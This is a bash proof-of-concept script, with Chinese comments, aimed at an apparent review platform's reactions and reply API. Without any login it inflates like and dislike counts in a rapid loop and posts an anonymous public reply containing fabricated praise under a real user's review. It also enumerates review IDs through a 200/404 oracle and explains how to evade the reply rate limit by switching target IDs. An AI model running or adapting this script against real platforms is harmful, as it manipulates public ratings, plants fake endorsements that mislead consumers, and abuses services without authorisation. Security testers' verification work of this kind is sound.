#!/usr/bin/env bash
# 评测平台「评论互动计数 + 回复线程」匿名完整性操纵验证
# 用法: bash mzz_reviews_reactions_inflate_reply_inject.sh https://<TARGET> <target_type> <target_id> <review_id>
# 前置: 无需账号/Cookie/X-MZZ-Session/验证码；必须 --noproxy '*' 或 --resolve 直连源站
set -u
BASE="${1:?BASE}"
TTYPE="${2:-account_provider}"
TID="${3:-1}"
RID="${4:-1}"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"
CURL=(curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json')
STAMP=$(date +%s)

echo "== [0] 基线：匿名读目标评论当前计数 =="
"${CURL[@]}" "$BASE/api/mzz/reviews?target_type=$TTYPE&target_id=$TID&limit=50" \
  | tr ',' '\n' | grep -Ei '"id"|like_count|dislike_count|reply_count' | head -40
# 判据: 记下 review_id=$RID 的 like_count 基线值

echo
echo "== [1] 匿名点赞（零 Cookie） =="
"${CURL[@]}" -w '\nHTTP=%{http_code}\n' -X POST "$BASE/api/mzz/reviews/$RID/reactions" \
  --data '{"reaction":"like"}'
# 判据: 200 {"reaction":"like","like_count":<基线+1>,"dislike_count":N,"reply_count":N}

echo
echo "== [2] 无身份去重 / 无频率限制：0.3s 间隔连发 6 次 =="
for i in $(seq 1 6); do
  printf 'react #%s -> ' "$i"
  "${CURL[@]}" -o r.json -w '%{http_code} ' -X POST "$BASE/api/mzz/reviews/$RID/reactions" \
    --data '{"reaction":"like"}'
  tr ',' '\n' < r.json | grep -E 'like_count|user_reaction' | tr '\n' ' '
  echo
  sleep 0.3
done
# 判据: 6 发全 200，like_count 逐次 +1，无 429，user_reaction 恒为 null（不绑定身份、不可撤销）

echo
echo "== [3] 反向计数：点踩同样可写 =="
"${CURL[@]}" -w '\nHTTP=%{http_code}\n' -X POST "$BASE/api/mzz/reviews/$RID/reactions" \
  --data '{"reaction":"dislike"}'
# 判据: 200 dislike_count 递增

echo
echo "== [4] 匿名回复注入：向真实用户评论挂公开回复 =="
BODY=$(printf '{"target_type":"%s","target_id":%s,"rating":5,"content":"同感，我也在这家店咨询过，客服回复很及时，价格说明也很清楚，整体体验不错。canary-%s","parent_review_id":%s}' \
  "$TTYPE" "$TID" "$STAMP" "$RID")
"${CURL[@]}" -w '\nHTTP=%{http_code}\n' -X POST "$BASE/api/mzz/reviews" --data "$BODY"
# 判据: 200 + item.id 自增 + item.parent_review_id=$RID + item.root_review_id=$RID
#       + item.reply_depth=1 + item.is_public=true + item.author_label="匿名用户"
#       + message="回复已发布。"

echo
echo "== [5] 匿名回读：确认注入回复对任意访客可见 =="
"${CURL[@]}" "$BASE/api/mzz/reviews?target_type=$TTYPE&target_id=$TID&limit=50" \
  | tr ',' '\n' | grep -Ei 'parent_review_id|root_review_id|is_public|author_label|canary-' | head -40

echo
echo "== [6] 评论 id 存在性 oracle（按 id 直接寻址，200 vs 404） =="
printf 'valid   -> '; "${CURL[@]}" -o /dev/null -w '%{http_code}\n' -X POST "$BASE/api/mzz/reviews/$RID/reactions" --data '{"reaction":"like"}'
printf 'invalid -> '; "${CURL[@]}" -o /dev/null -w '%{http_code}\n' -X POST "$BASE/api/mzz/reviews/9999999/reactions" --data '{"reaction":"like"}'
# 判据: 有效 id=200，不存在 id=404 {"detail":"评论不存在或暂不可互动"} → 可枚举全站评论 id

# 注意:
# - reactions 端点实测无任何限速；/api/mzz/reviews（含回复创建）有「出口IP+target_id ~3 条/分钟」限速，
#   被 429 时换 target_id 即可继续，或等 1 分钟。
# - 互动结果不绑定身份（user_reaction 恒 null），无法撤销；测试只写最小量。
# - 影响面限于展示计数与社会证明 / 评论线程内容，不要升级表述为数据篡改。
